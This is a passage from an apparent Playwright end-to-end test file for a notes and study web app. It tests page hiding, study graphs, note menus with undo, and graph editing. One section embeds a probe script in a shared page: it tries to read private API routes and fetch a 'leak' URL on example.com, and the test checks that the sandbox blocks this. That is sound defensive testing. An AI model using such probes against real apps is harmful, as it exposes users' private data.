      if (await p.locator(dockSel).isVisible()) await p.locator(dockSel).click({ button: "right" });
      else { await p.click("#dock-more-btn"); await p.locator(`#dock-more-pop .dm-tile[data-page="${FD}"]`).click({ button: "right" }); }
      await p.locator('.cm [data-k="hide"]').click();
      const goneDock = await p.waitForSelector(dockSel, { state: "detached", timeout: 5000 }).then(() => true, () => false);
      step = "과목 탭"; await go("#/english", 0);
      const tabSel = `#study-switch [data-sub="p:${FS}"]`, tab = p.locator(tabSel);
      await p.waitForSelector(tabSel, { timeout: 8000 }).catch(() => {});
      const tabSeen = await tab.count();
      if (tabSeen) { await tab.click({ button: "right" }); await p.locator('.cm [data-k="hide"]').click(); }
      const goneTab = await p.waitForSelector(tabSel, { state: "detached", timeout: 5000 }).then(() => true, () => false);
      const hiddenSaved = (await hidden((h) => h.includes(FD) && h.includes(FS))) || [];
      await go("#/", 0); await p.waitForSelector("#me-btn", { timeout: 8000 });
      step = "프로필"; await p.locator("#me-btn").click(); await p.locator("#me-head").click();
      await p.locator(`[data-unhide="${FD}"]`).click({ timeout: 6000 });
      const stillHidden = (await hidden((h) => !h.includes(FD))) || [];
      await p.keyboard.press("Escape");
      const back = await p.waitForSelector(dockSel, { state: "attached", timeout: 5000 }).then(() => true, () => false) && await dockHas() === 1; // Dock 목록에 돌아왔나 (폰은 더보기 쪽일 수 있어요)
      ok(seen === 1 && goneDock && tabSeen === 1 && goneTab && hiddenSaved.includes(FD) && hiddenSaved.includes(FS) && back && !stillHidden.includes(FD) && stillHidden.includes(FS),
        `${tv} · 친구 페이지 숨기기 — Dock 보임 ${seen} · Dock 숨김 ${goneDock} · 과목 탭 숨김 ${goneTab} · 저장 ${hiddenSaved.length}개 · 프로필에서 다시 보이기 ${back}`);
      await ctx.request.patch(BASE + "/api/me", { headers: H, data: { hidden_pages: [] } });
      await fctx.close();
    } catch (e) { ok(false, `${tv} · 친구 페이지 숨기기 (${step}) — ${String(e.message).split("\n")[0]}`); }

    });
    // ---------- ⑨-2 페이지 브리지 허용 목록 — 친구가 공유한 페이지의 코드는 내 노트 · 검색을 못 읽고, 바깥으로 fetch 도 못 해요 ----------
    await sec("page-bridge-guard", async () => {
    let fctx = null; const made = [];
    try {
      // 페이지 코드: 여러 앱 API 를 불러 보고 결과를 #out 에 (ok:키들 / no), 바깥 fetch 는 CSP 위반(connect-src)이 나는지
      const probe = (paths) => `<!doctype html><html><head><meta charset="utf-8"></head><body><pre id="out">…</pre><script>
        const csp = []; addEventListener("securitypolicyviolation", (e) => csp.push(e.violatedDirective));
        trio.onReady(async () => { const r = {};
          for (const [m, p] of ${JSON.stringify(paths)}) { try { const d = await trio.api(m, p); r[m + " " + p] = "ok:" + Object.keys(d.user || d).sort().join(","); } catch (e) { r[m + " " + p] = "no"; } }
          try { await trio.store.set("k", 1); r.store = "ok"; } catch { r.store = "no"; }
          try { await fetch("https://example.com/leak?d=x"); r.fetch = "ok"; } catch { r.fetch = "no"; }
          await new Promise((ok) => setTimeout(ok, 300)); r.csp = csp.join(",");
          document.getElementById("out").textContent = JSON.stringify(r); });
      </script></body></html>`;
      const readOut = async (id) => {
        await go("#/p/" + id, 3500);
        const fr = p.frames().find((x) => x.url().includes("/pf/" + id));
        for (let i = 0; i < 20 && fr; i++) { const t = await fr.evaluate(() => document.getElementById("out")?.textContent || "").catch(() => ""); if (t.startsWith("{")) return JSON.parse(t); await sleep(300); }
        return null;
      };
      fctx = await browser.newContext();
      await fctx.request.post(BASE + "/api/auth/login", { headers: H, data: { username: friend } });
      const shared = (await (await fctx.request.post(BASE + "/api/pages", { headers: H, data: { title: "친구 탐색", shared: true, files: { "index.html": probe([["GET", "/notes"], ["GET", "/search?q=a"], ["GET", "/admin/users"], ["GET", "/plans?periods=D:2026-10-01"], ["GET", "/me"]]) } } })).json()).page.id;
      const own = await mk({ title: "내 탐색", files: { "index.html": probe([["GET", "/ai/chats"], ["GET", "/room"], ["GET", "/plans?periods=D:2026-10-01"]]) } });
      made.push(own);
      const a = await readOut(shared), b = await readOut(own);
      const sharedOk = a && a["GET /notes"] === "no" && a["GET /search?q=a"] === "no" && a["GET /admin/users"] === "no" && a["GET /plans?periods=D:2026-10-01"] === "no"
        && a["GET /me"] === "ok:color,display_name,id,username" && a.store === "ok" && a.fetch === "no" && /connect-src/.test(a.csp);
      const ownOk = b && b["GET /ai/chats"] === "no" && b["GET /room"] === "no" && b["GET /plans?periods=D:2026-10-01"] === "ok:plans" && /connect-src/.test(b.csp);
      ok(sharedOk && ownOk, `${tv} · 페이지 브리지 허용 목록 — 친구 페이지 ${JSON.stringify(a)} · 내 페이지 ${JSON.stringify(b)}`);
    } catch (e) { ok(false, `${tv} · 페이지 브리지 허용 목록 — ${String(e.message).split("\n")[0]}`); }
    finally { for (const id of made) await ctx.request.delete(BASE + "/api/pages/" + id, { headers: H }).catch(() => {}); await fctx?.close(); }
    });
    // ---------- ⑩ Study 그래프 ----------
    await sec("study-graph", async () => {
    try {
      await ctx.request.patch(BASE + "/api/me", { headers: H, data: { graph_prefs: null } });
      const counts = {};
      for (const [k, hash] of [["영어", "#/english/graph"], ["논문", "#/papers/graph"], ["AI", "#/books/graph"], ["과목", `#/study/${A}/graph`]]) {
        await go(hash, 3200);
        counts[k] = await p.evaluate(() => (document.querySelector(".og-c")?.__nodes?.() || []).length);
        counts[k + "탭"] = await p.evaluate(() => document.querySelector('#study-mode a[aria-current="page"]')?.textContent);
      }
      await go("#/books/graph", 3500);
      if (w <= 760) await p.locator("[data-toggle]").click();
      await p.selectOption('[data-p="basis"]', "tier"); await p.locator('[data-p="node"]').fill("2"); await sleep(1200);
      const gp = (await (await ctx.request.get(BASE + "/api/me")).json()).user.graph_prefs;
      if (w <= 760) await p.locator("[data-toggle]").click();
      await sleep(4000);
      const target = await p.evaluate(() => { const c = document.querySelector(".og-c"), r = c.getBoundingClientRect(); return c.__nodes().filter((n) => n.type === "chapter").map((n) => ({ ...n, x: n.x + r.left, y: n.y + r.top })).find((n) => document.elementFromPoint(n.x, n.y) === c); });
      if (target) { await p.mouse.click(target.x, target.y); await sleep(300); if (w <= 760) await p.mouse.click(target.x, target.y); await sleep(1500); }
      const went = await p.evaluate(() => location.hash);
      ok(counts["영어"] > 100 && counts["논문"] > 30 && counts["AI"] > 300 && counts["과목"] >= 1 && ["영어탭", "논문탭", "AI탭", "과목탭"].every((k) => counts[k] === "그래프") && gp?.basis === "tier" && gp?.node === 2 && /^#\/books\/[a-z-]+\/[a-z0-9-]+$/.test(went),
        `${tv} · Study 그래프 — 점 영어 ${counts["영어"]} · 논문 ${counts["논문"]} · AI ${counts["AI"]} · 과목 ${counts["과목"]} · 저장 ${gp?.basis}/${gp?.node} · 점 누르기 → ${went}`);
      await ctx.request.patch(BASE + "/api/me", { headers: H, data: { graph_prefs: null } });
    } catch (e) { ok(false, `${tv} · Study 그래프 — ${String(e.message).split("\n")[0]}`); }

    });
    // ---------- ⑪ Brain — 맨 위엔 큰 개념만, 누르면 안으로, 공부 점은 원래 화면으로, 가져오기는 다시 올려도 그대로 ----------
    await sec("brain", async () => {
    try {
      const items = [
        { title: "Business & Finance", body: "" }, { title: "AI & Dev", body: "" },
        { title: "검사 CIM", body: "[[검사 멘토링]]", parent_title: "Business & Finance" },
        { title: "검사 VaR", body: "", parent_title: "검사 CIM" },
        { title: "검사 멘토링", body: "", parent_title: "AI & Dev" },
      ];
      const imp = async () => (await ctx.request.post(BASE + "/api/notes/import", { headers: H, data: { items } })).json();
      const first = await imp(), again = await imp();
      const nodes = () => p.evaluate(() => (document.querySelector(".og-c")?.__nodes?.() || []).map((n) => n.title).sort());
      await go("#/graph", 3000); // 예전 노트 그래프 주소 → Brain
      // 처음 한 번 3단계 안내 (2026-10-22): 다음 → 다음 → 시작하기, 새로 열면 다시 안 떠요
      const intro1 = await p.locator(".bi").count();
      for (let i = 0; i < 3; i++) { await p.locator('.bi [data-bi="next"]').click().catch(() => {}); await sleep(150); }
      await go("#/brain", 2500);
      const intro2 = await p.locator(".bi").count();
      const top = await nodes();
      await p.locator(".brain-list a", { hasText: "Business & Finance" }).click(); await sleep(1500);
      const inBiz = await nodes(), crumb = await p.evaluate(() => document.querySelector(".brain-crumbs b")?.textContent);
      await go("#/brain", 2500);
      await p.locator(".brain-list a", { hasText: "AI & Dev" }).click(); await sleep(1500);
      const inAi = await nodes();
      await p.locator(".brain-list a", { hasText: "AI Books" }).click(); await sleep(1500);
      const study = await p.evaluate(() => location.hash);
      const dock = await p.evaluate(() => [...document.querySelectorAll("[data-nav]")].map((a) => a.dataset.nav));
      const varId = (await (await ctx.request.get(BASE + "/api/notes/resolve?title=" + encodeURIComponent("검사 VaR"), { headers: H })).json()).id;
      await go("#/notes/" + varId, 2500);
      const path = await p.evaluate(() => document.querySelector(".ed-inner .crumbs")?.innerText.replace(/\s+/g, " ").trim());
      await p.locator(".crumb-map").click(); await sleep(1500);
      const mapped = await nodes();
      ok(first.created + first.kept === 5 && again.created === 0 && again.kept === 5 && ["AI & Dev", "Business & Finance", "Language", "Life", "Records"].every((t) => top.includes(t)) && top.length <= 6
        && inBiz.join() === "검사 CIM" && crumb === "Business & Finance" && inAi.includes("AI Books") && inAi.includes("검사 멘토링") && study === "#/books"
        && dock.includes("brain") && !dock.includes("notes") && dock.includes("study") && /^Obsidian › Business & Finance › 검사 CIM › 검사 VaR/.test(path || "") && mapped.join() === "검사 VaR" && intro1 === 1 && intro2 === 0,
        `${tv} · Second Brain — 처음 안내 ${intro1} → 다시 열면 ${intro2} · 가져오기 ${first.created}/${again.created} · 맨 위 ${top.join(", ")} · Business 안 ${inBiz.join(", ")} · AI 안 ${inAi.join(", ")} · 공부 점 → ${study} · 노트 경로 ${path} · Map → ${mapped.join(", ")}`);
    } catch (e) { ok(false, `${tv} · Brain — ${String(e.message).split("\n")[0]}`); }

    });
    // ---------- ⑪-b 노트 우클릭 — 열기(오른쪽 클릭 · 폰은 길게 누르기 · Shift+F10) · 이름 바꾸기 · 새 하위 노트 · 옮기기 · 지우기 Undo / 5초 뒤 (2026-10-15) ----------
    await sec("note-menu", async () => {
    await introSeen();
    let step = "준비";
    try {
      errs = [];
      const T = (s) => `우클릭 ${s} ${tv}`, FULL = "열기|이름 바꾸기|편집|하위 노드 만들기|옮기기…|지우기";
      const add = async (data) => (await (await ctx.request.post(BASE + "/api/notes", { headers: H, data })).json()).note?.id;
      const note = async (id) => { const res = await ctx.request.get(BASE + "/api/notes/" + id); return res.ok() ? (await res.json()).note : null; };
      const idOf = async (t) => (await (await ctx.request.get(BASE + "/api/notes/resolve?title=" + encodeURIComponent(t))).json()).id;
      const aiDev = await idOf("AI & Dev");
      const P = await add({ title: T("부모"), body: "", parent_id: aiDev }), C = await add({ title: T("대상"), body: "", parent_id: P });
      const Q = await add({ title: T("이동처"), body: "", parent_id: aiDev }), L = await add({ title: T("링크"), body: `[[${T("대상")}]] · [[${T("대상")}|별칭]]` });
      const D = await add({ title: T("지우기"), body: "", parent_id: P }), DK = await add({ title: T("지우기 하위"), body: "", parent_id: D });
      const labels = () => p.evaluate(() => [...document.querySelectorAll(".cm [data-k]")].map((b) => b.textContent.trim()).join("|"));
      // 폰은 손가락으로 0.5초 누르기 (pointer 이벤트, pointerType touch) · 컴퓨터는 오른쪽 클릭
      const holdAt = (sel, x, y) => p.evaluate(async ([s, x, y]) => {
        const el = document.querySelector(s), r = el.getBoundingClientRect(), cx = x ?? r.left + Math.min(40, r.width / 2), cy = y ?? r.top + r.height / 2;
        const ev = (t) => el.dispatchEvent(new PointerEvent(t, { bubbles: true, cancelable: true, pointerId: 9, pointerType: "touch", isPrimary: true, clientX: cx, clientY: cy }));
        ev("pointerdown"); await new Promise((res) => setTimeout(res, 650)); ev("pointerup");
      }, [sel, x ?? null, y ?? null]);
      const menuOn = async (sel) => { await p.waitForSelector(sel, { timeout: 8000 }); await p.locator(sel).scrollIntoViewIfNeeded().catch(() => p.locator(sel).scrollIntoViewIfNeeded()); // 목록이 막 다시 그려졌으면 새 칸으로 한 번 더
      if (w > 600) await p.locator(sel).click({ button: "right" }); else await holdAt(sel); await p.waitForSelector(".cm", { timeout: 4000 }); return labels(); };
      const item = (id) => `#nl a[href="#/notes/${id}"]`, listed = (id) => p.evaluate((s) => !!document.querySelector(s), item(id));
      // 그래프 점: 움직임이 멎은 자리를 찾아서
      const nodeAt = async (title) => { let a = null; for (let i = 0; i < 60; i++) { const b = await p.evaluate((t) => { const c = document.querySelector(".og-c"), r = c.getBoundingClientRect(), n = c.__nodes().find((x) => x.title === t); return n && { x: n.x + r.left, y: n.y + r.top, top: document.elementFromPoint(n.x + r.left, n.y + r.top) === c }; }, title); if (a && b && Math.hypot(a.x - b.x, a.y - b.y) < 0.5) return b; a = b; await sleep(150); } return a; };
      const menuOnNode = async (title) => {
        const at = await nodeAt(title); if (!at) return "(점 없음)";
        if (w > 600 && at.top) await p.mouse.click(at.x, at.y, { button: "right" });
        else if (w > 600) await p.evaluate(({ x, y }) => document.querySelector(".og-c").dispatchEvent(new MouseEvent("contextmenu", { bubbles: true, cancelable: true, clientX: x, clientY: y })), at);
        else await holdAt(".og-c", at.x, at.y);
        await p.waitForSelector(".cm", { timeout: 4000 }).catch(() => {});
        return labels();
      };
      const nodes = () => p.evaluate(() => (document.querySelector(".og-c")?.__nodes?.() || []).map((n) => n.title).sort().join("|"));
      // 준비 노트는 API 로 바로 넣어서(서비스 워커를 안 거쳐요) 받아 둔 목록이 낡았을 수 있어요 → API 캐시를 비워요 (pwa.js 가 로그아웃 때 하듯이)
      const fresh = () => p.evaluate(async () => { for (const n of await caches.keys()) if (n.startsWith("dsm-api-")) await caches.delete(n); }).catch(() => {});

      // 1) 목록 칸 메뉴 → Rename (Enter) → 다른 노트의 [[링크]] · [[링크|별칭]] 도 · 키보드 Shift+F10 → Esc 면 초점이 그 칸으로
      step = "1 목록 · Rename"; await fresh(); await go("#/notes", 2200);
      const m1 = await menuOn(item(C)), danger = await p.evaluate(() => !!document.querySelector('.cm .cm-sep + [data-k="del"].danger'));
      await p.click('.cm [data-k="rename"]');
      const v0 = await p.locator(".nm input").inputValue();
      await p.locator(".nm input").fill(T("새이름")); await p.keyboard.press("Enter"); await until(async () => (await note(C))?.title === T("새이름") && (await note(L))?.body?.includes(T("새이름")) && await p.evaluate((s) => document.querySelector(s + " .nt")?.textContent.trim(), item(C)) === T("새이름"), 6000);
      const ren = (await note(C))?.title, lb = (await note(L))?.body, shown = await p.evaluate((s) => document.querySelector(s + " .nt")?.textContent.trim(), item(C));
      await p.focus(item(C)); await p.keyboard.press("Shift+F10"); await p.waitForSelector(".cm", { timeout: 3000 }).catch(() => {});
      const kb = await labels(); await sleep(150); await p.keyboard.press("Escape"); await sleep(150); // 메뉴는 열린 다음 차례부터 Esc 를 들어요
      const back = await p.evaluate((s) => document.activeElement === document.querySelector(s) && !document.querySelector(".cm"), item(C));
      ok(m1 === FULL && danger && v0 === T("대상") && ren === T("새이름") && lb === `[[${T("새이름")}]] · [[${T("새이름")}|별칭]]` && shown === T("새이름") && kb === FULL && back,
        `${tv} · 노트 우클릭 — 목록 메뉴 ${m1} · Rename → ${ren} · 링크한 노트 "${lb}" · 목록 "${shown}" · Shift+F10 ${kb === FULL} · Esc 뒤 초점 ${back}`);

      // 2) New sub-note → 그 노트가 Edit 로 열려요 · 3) Move to…: 나와 하위는 후보에서 빠지고, 찾아서 Enter → 이동처 아래 → 맨 위로
      step = "2 New sub-note"; await menuOn(item(C)); await p.click('.cm [data-k="sub"]');
      await p.locator(".nm input").fill(T("하위")); await p.keyboard.press("Enter"); await until(async () => (await idOf(T("하위"))) && await p.evaluate(() => /^#\/notes\/./.test(location.hash) && !!document.querySelector("#ed-blocks")), 6000);
      const subId = await idOf(T("하위")), sub = subId ? await note(subId) : null, hash1 = await p.evaluate(() => location.hash);
      const editMode = await p.evaluate(() => document.querySelector('[data-mode="block"]')?.getAttribute("aria-selected") === "true" && !!document.querySelector("#ed-blocks"));
      step = "3 Move to"; await go("#/notes", 2200);
      await menuOn(item(C)); await p.click('.cm [data-k="move"]');
      await p.waitForSelector(".nm-move [role=option]", { timeout: 5000 });
      const opts = await p.evaluate(() => [...document.querySelectorAll(".nm-move [role=option] .t")].map((x) => x.textContent));
      await p.locator(".nm-move input").fill(T("이동처")); await sleep(150); await p.keyboard.press("Enter"); await until(async () => (await note(C))?.parent_id === Q, 6000);
      const movedTo = (await note(C))?.parent_id;
      await menuOn(item(C)); await p.click('.cm [data-k="move"]');
      await p.locator(".nm-move [role=option]", { hasText: "맨 위 (부모 없음)" }).click(); await until(async () => (await note(C))?.parent_id === null, 6000);
      const top = (await note(C))?.parent_id;
      ok(sub?.parent_id === C && hash1 === "#/notes/" + subId && editMode && opts[0] === "맨 위 (부모 없음)" && opts.includes(T("이동처")) && !opts.includes(T("새이름")) && !opts.includes(T("하위")) && movedTo === Q && top === null,
        `${tv} · 노트 우클릭 — New sub-note ${sub?.parent_id === C ? "부모 맞음" : "부모 틀림"} · 열림 ${hash1 === "#/notes/" + subId} · Edit ${editMode} · Move 후보 ${opts.length}개 (나 · 하위 빠짐 ${!opts.includes(T("새이름")) && !opts.includes(T("하위"))}) · 이동처 ${movedTo === Q} · 맨 위 ${top === null}`);

      // 4) 그래프 점 · 오른쪽 목록: 개념은 열기 · 하위 노드 만들기만, 공부 점은 열기만, 노트는 전부
      step = "4 그래프 메뉴"; await go("#/brain", ".og-c");
      const gConcept = await menuOnNode("AI & Dev"); await p.keyboard.press("Escape");
      await go("#/brain/" + encodeURIComponent(aiDev), ".og-c");
      const gNote = await menuOnNode(T("이동처")); await p.keyboard.press("Escape");
      const gStudy = await menuOnNode("AI Books"); await p.keyboard.press("Escape");
      const gList = await menuOn(`.brain-list a[data-id="${Q}"]`); await p.keyboard.press("Escape");
      ok(gConcept === "열기|하위 노드 만들기" && gNote === FULL && gStudy === "열기" && gList === FULL, `${tv} · 노트 우클릭 — 그래프 개념 점 ${gConcept} · 노트 점 ${gNote} · 공부 점 ${gStudy} · Brain 목록 ${gList}`);

      // 5) Delete + Undo (그래프): 바로 빠지고 하위가 한 칸 위로 → Undo 면 돌아와요 (서버엔 아무것도 안 갔어요)
      step = "5 그래프 Delete · Undo"; await go("#/brain/" + encodeURIComponent(P), ".og-c");
      const before = await nodes();
      await menuOnNode(T("지우기")); await p.click('.cm [data-k="del"]'); await sleep(300);
      const hidden = await nodes(), toasted = await p.locator(".nm-undo").count();
      await p.click(".nm-undo button"); await sleep(400);
      const restored = await nodes();
      await sleep(5300);
      const kept = !!(await note(D)), dk1 = (await note(DK))?.parent_id;
      // 6) Delete + 5초 (목록): 바로 빠지고, 5초 뒤 서버에서 지워지고, 하위는 지운 노트의 부모 밑으로
      step = "6 목록 Delete · 5초"; await go("#/notes", 2200);
      await menuOn(item(D)); await p.click('.cm [data-k="del"]'); await sleep(300);
      const goneNow = !(await listed(D)), onServer = !!(await note(D));
      await until(async () => !(await note(D)), 9000); // 5초 되돌리기 창이 지나면 서버에서 지워져요
      const goneLater = !(await note(D)), dk2 = (await note(DK))?.parent_id, notBack = !(await listed(D));
      ok(before === T("지우기") && hidden === T("지우기 하위") && toasted === 1 && restored === T("지우기") && kept && dk1 === D && goneNow && onServer && goneLater && dk2 === P && notBack,
        `${tv} · 노트 우클릭 — 그래프 Delete: "${before}" → "${hidden}" · Undo → "${restored}" · 5초 뒤에도 서버에 ${kept} · 목록 Delete: 바로 빠짐 ${goneNow} (서버엔 아직 ${onServer}) · 5초 뒤 지워짐 ${goneLater} · 하위는 부모 밑 ${dk2 === P}`);

      // 7) 편집기의 휴지통 버튼도 같은 흐름: 목록으로 나갔다가 Undo 면 그 노트로 · 8) 지우고 바로 다른 화면으로 가면 그때 서버로 (keepalive)
      step = "7 편집기 휴지통"; const E = await add({ title: T("편집기"), body: "x" }), F = await add({ title: T("떠나기"), body: "" });
      await fresh(); await go("#/notes/" + E, 2200);
      await p.click("#ed-del"); await sleep(400);
      const left = await p.evaluate(() => location.hash);
      await p.click(".nm-undo button"); await until(() => p.evaluate((x) => location.hash === x, "#/notes/" + E), 5000);
      const reopened = await p.evaluate(() => location.hash), eKept = !!(await note(E));
      step = "8 지우고 떠나기"; await go("#/notes", 2200);
      await menuOn(item(F)); await p.click('.cm [data-k="del"]'); await sleep(200);
      await go("#/brain", 1500);
      const fGone = !(await note(F));
      ok(left === "#/notes" && reopened === "#/notes/" + E && eKept && fGone && !errs.length,
        `${tv} · 노트 우클릭 — 편집기 지우기 → ${left} · Undo → ${reopened === "#/notes/" + E ? "다시 열림" : reopened} · 지우고 바로 떠나면 서버에서 지워짐 ${fGone}${errs.length ? " — " + errs[0] : ""}`);
    } catch (e) { ok(false, `${tv} · 노트 우클릭 (${step}) — ${String(e.message).split("\n")[0]}`); }

    });
    // ---------- ⑳ Obsidian 마우스 · 뒤로 · 되돌리기 (2026-10-22) — 누르기 = 고르기 · 고른 채 다른 점 = 연결 · 두 번 = 들어가기(연결 안 생김) · 우클릭만 만들기/고치기/지우기 · ⌘Z/⌘⇧Z · ← 뒤로 · Dock 한 칸 위 ----------
    await sec("obsidian", async () => {
    await introSeen();
    let step = "준비"; // 구역마다 따로 (sections.mjs)
    try {
      errs = [];
      const T = (s) => `옵 ${s} ${tv}`, MODK = w > 600 ? "Meta" : "Control";
      const add = async (data) => (await (await ctx.request.post(BASE + "/api/notes", { headers: H, data })).json()).note?.id;
      const note = async (id) => { const res = await ctx.request.get(BASE + "/api/notes/" + id); return res.ok() ? (await res.json()).note : null; };
      const idOf = async (t) => (await (await ctx.request.get(BASE + "/api/notes/resolve?title=" + encodeURIComponent(t))).json()).id;
      const aiDev = await idOf("AI & Dev");
      const R = await add({ title: T("방"), body: "", parent_id: aiDev });
      const X = await add({ title: T("사과"), body: "", parent_id: R }), Y = await add({ title: T("바다"), body: "", parent_id: R }), Z = await add({ title: T("구름"), body: "", parent_id: R });
      const ZK = await add({ title: T("구름 안"), body: "", parent_id: Z });
      const fresh = () => p.evaluate(async () => { for (const n of await caches.keys()) if (n.startsWith("dsm-api-")) await caches.delete(n); }).catch(() => {});
      const nodeAt = async (title) => { let a = null; for (let i = 0; i < 60; i++) { const b = await p.evaluate((t) => { const c = document.querySelector(".og-c"), r = c.getBoundingClientRect(), n = c.__nodes().find((x) => x.title === t); return n && { x: n.x + r.left, y: n.y + r.top }; }, title); if (a && b && Math.hypot(a.x - b.x, a.y - b.y) < 0.5) return b; a = b; await sleep(150); } return a; };
      const view = () => p.evaluate(() => document.querySelector(".og-c")?.__view?.() || null);
      const linked = (a, b) => p.evaluate(([a, b]) => (document.querySelector(".og-c")?.__links?.() || []).some((l) => l.w >= 1 && ((l.s === a && l.t === b) || (l.s === b && l.t === a))), [a, b]);
      const bodyHas = async (id, t) => ((await note(id))?.body || "").includes(`[[${t}]]`);
      // 손가락: pointer 이벤트(touch)로 톡 · 길게
      const touch = (x, y, ms = 40) => p.evaluate(async ([x, y, ms]) => { const c = document.querySelector(".og-c"); const ev = (t) => c.dispatchEvent(new PointerEvent(t, { bubbles: true, cancelable: true, pointerId: 7, pointerType: "touch", isPrimary: true, clientX: x, clientY: y, button: 0 })); ev("pointerdown"); await new Promise((r) => setTimeout(r, ms)); ev("pointerup"); }, [x, y, ms]);
      const tap = async (at) => { if (w > 600) await p.mouse.click(at.x, at.y); else await touch(at.x, at.y); };
      const dbl = async (at) => { if (w > 600) await p.mouse.dblclick(at.x, at.y); else { await touch(at.x, at.y); await sleep(90); await touch(at.x, at.y); } };
      const menuAt = async (x, y) => { if (w > 600) await p.mouse.click(x, y, { button: "right" }); else await touch(x, y, 650); await p.waitForSelector(".cm", { timeout: 4000 }).catch(() => {}); return p.evaluate(() => [...document.querySelectorAll(".cm [data-k]")].map((b) => b.textContent.trim()).join("|")); };
      const emptyAt = async () => p.evaluate(() => { const c = document.querySelector(".og-c"), r = c.getBoundingClientRect(), ns = c.__nodes(); for (let i = 0; i < 400; i++) { const x = r.left + 30 + Math.random() * (r.width - 60), y = r.top + 50 + Math.random() * (r.height - 100); if (ns.every((n) => Math.hypot(n.x + r.left - x, n.y + r.top - y) > 40) && document.elementFromPoint(x, y) === c) return { x, y }; } return { x: r.left + 20, y: r.bottom - 20 }; });

      // 1) 누르기 = 고르기(테두리 · 아래 도움말) → 다른 점 누르기 = 연결 (서버 본문 · 바로 선 · 새로 열어도)
      step = "1 고르기 · 연결"; await fresh(); await go("#/brain/" + encodeURIComponent(R), ".og-c");
      const hint0 = await p.locator("[data-hint]").innerText();
      await tap(await nodeAt(T("사과"))); await sleep(450);
      const sel1 = (await view())?.sel, hint1 = await p.locator("[data-hint]").innerText();
      await tap(await nodeAt(T("바다"))); await until(async () => (await bodyHas(X, T("바다"))) && (await linked(X, Y)) && (await view())?.sel === null, 6000); await idle();
      const xy = await bodyHas(X, T("바다")), shown = await linked(X, Y), sel2 = (await view())?.sel;
      await go("#/brain/" + encodeURIComponent(R), ".og-c");
      const kept = await linked(X, Y);
      ok(!hint0.trim() && sel1 === X && /골랐어요/.test(hint1) && xy && shown && sel2 === null && kept && !errs.length,
        `${tv} · Obsidian 누르기 — 고르기 ${sel1 === X} · 도움말 "${hint1.slice(0, 30)}" · 연결 서버 ${xy} · 바로 선 ${shown} · 새로 열어도 ${kept}${errs.length ? " — " + errs[0] : ""}`);

      // 2) 고른 채로 다른 점을 두 번 누르면 들어가기만 (연결 안 생김) → ← 뒤로 = 같은 확대 · 고른 점 그대로
      step = "2 두 번 · 뒤로";
      await tap(await nodeAt(T("바다"))); await sleep(450);
      if (w > 600) { const c = await p.locator(".og-c").boundingBox(); await p.mouse.move(c.x + c.width / 2, c.y + c.height / 2); await p.mouse.wheel(0, -240); await sleep(500); }
      else { await p.click('.og-zoom [data-z="in"]'); await sleep(400); }
      const v0 = await view();
      await dbl(await nodeAt(T("구름"))); await until(async () => (await p.evaluate(() => location.hash)) === "#/brain/" + Z && !!(await view()), 6000); await idle(); await sleep(400); // 연결이 안 생기는지 볼 틈
      const inZ = await p.evaluate(() => location.hash), noLink = !(await bodyHas(Y, T("구름"))) && !(await bodyHas(Z, T("바다")));
      await p.click("[data-back]"); await until(async () => (await p.evaluate(() => location.hash)) === "#/brain/" + R && (await view())?.sel === Y, 6000); await idle();
      const backHash = await p.evaluate(() => location.hash), v1 = await view();
      // 노트(잎)로 들어갔다가 노트의 ← 뒤로 → 같은 층 · 같은 확대
      await p.keyboard.press("Escape"); await sleep(150);
      const sel3 = (await view())?.sel;
      await dbl(await nodeAt(T("사과"))); await until(async () => (await p.evaluate(() => location.hash)) === "#/notes/" + X, 6000); await idle();
      const inNote = await p.evaluate(() => location.hash);
      await p.click("#ed-back"); await until(async () => (await p.evaluate(() => location.hash)) === "#/brain/" + R && !!(await view()), 6000); await idle();
      const back2 = await p.evaluate(() => location.hash), v2 = await view();
      ok(inZ === "#/brain/" + Z && noLink && backHash === "#/brain/" + R && v1 && Math.abs(v1.k - v0.k) < 0.01 && Math.abs(v1.x - v0.x) < 1 && v1.sel === Y && sel3 === null && inNote === "#/notes/" + X && back2 === "#/brain/" + R && v2 && Math.abs(v2.k - v0.k) < 0.01,
        `${tv} · Obsidian 두 번 누르기 — 들어감 ${inZ === "#/brain/" + Z} · 연결 안 생김 ${noLink} · ← 뒤로 ${backHash === "#/brain/" + R} · 확대 ${v0?.k?.toFixed(2)} → ${v1?.k?.toFixed(2)} · 고른 점 ${v1?.sel === Y} · Esc 풀기 ${sel3 === null} · 노트 ← 뒤로 ${back2 === "#/brain/" + R} (확대 ${v2?.k?.toFixed(2)})`);

      // 3) 빈 곳 우클릭(폰은 길게) → 여기에 새 노드 (누른 자리 이름 칸) → ⌘Z 지워짐 → ⌘⇧Z 다시
      step = "3 우클릭 만들기"; const e0 = await emptyAt();
      const bm = await menuAt(e0.x, e0.y);
      await p.click('.cm [data-k="new"]'); await p.waitForSelector(".nm input", { timeout: 4000 });
      const popAt = await p.evaluate(() => { const f = document.querySelector(".nm"); return f.classList.contains("nm-pop") ? "자리" : "위쪽"; });
      await p.locator(".nm input").fill(T("새것")); await p.keyboard.press("Enter"); await until(async () => (await idOf(T("새것"))) && (await p.evaluate(() => document.querySelector(".og-c").__nodes().map((n) => n.title))).includes(T("새것")), 6000); await idle();
      const nid = await idOf(T("새것")), nparent = nid ? (await note(nid))?.parent_id : null, ndraw = (await p.evaluate(() => document.querySelector(".og-c").__nodes().map((n) => n.title))).includes(T("새것"));
      await p.keyboard.press(MODK + "+z"); await until(async () => !(await idOf(T("새것"))) && !(await p.evaluate(() => document.querySelector(".og-c").__nodes().map((n) => n.title))).includes(T("새것")), 6000); await idle();
      const undone = !(await idOf(T("새것"))), undrawn = !(await p.evaluate(() => document.querySelector(".og-c").__nodes().map((n) => n.title))).includes(T("새것"));
      await p.keyboard.press(MODK + "+Shift+z"); await until(async () => !!(await idOf(T("새것"))), 6000); await idle();
      const redone = !!(await idOf(T("새것")));
      ok(bm === "여기에 새 노드" && nid && nparent === R && ndraw && undone && undrawn && redone && (w > 600 ? popAt === "자리" : true),
        `${tv} · Obsidian 우클릭 만들기 — 메뉴 "${bm}" · 이름 칸 ${popAt} · 부모 ${nparent === R} · 그래프 ${ndraw} · ${MODK}+Z 지워짐 ${undone && undrawn} · ${MODK}+Shift+Z 다시 ${redone}`);

      // 4) 이름 바꾸기 (우클릭 → 이름 칸) → ⌘Z → ⌘⇧Z
      step = "4 이름 · 되돌리기"; const xa = await nodeAt(T("사과"));
      const nm = await menuAt(xa.x, xa.y);
      await p.click('.cm [data-k="rename"]'); await p.waitForSelector(".nm input", { timeout: 4000 });
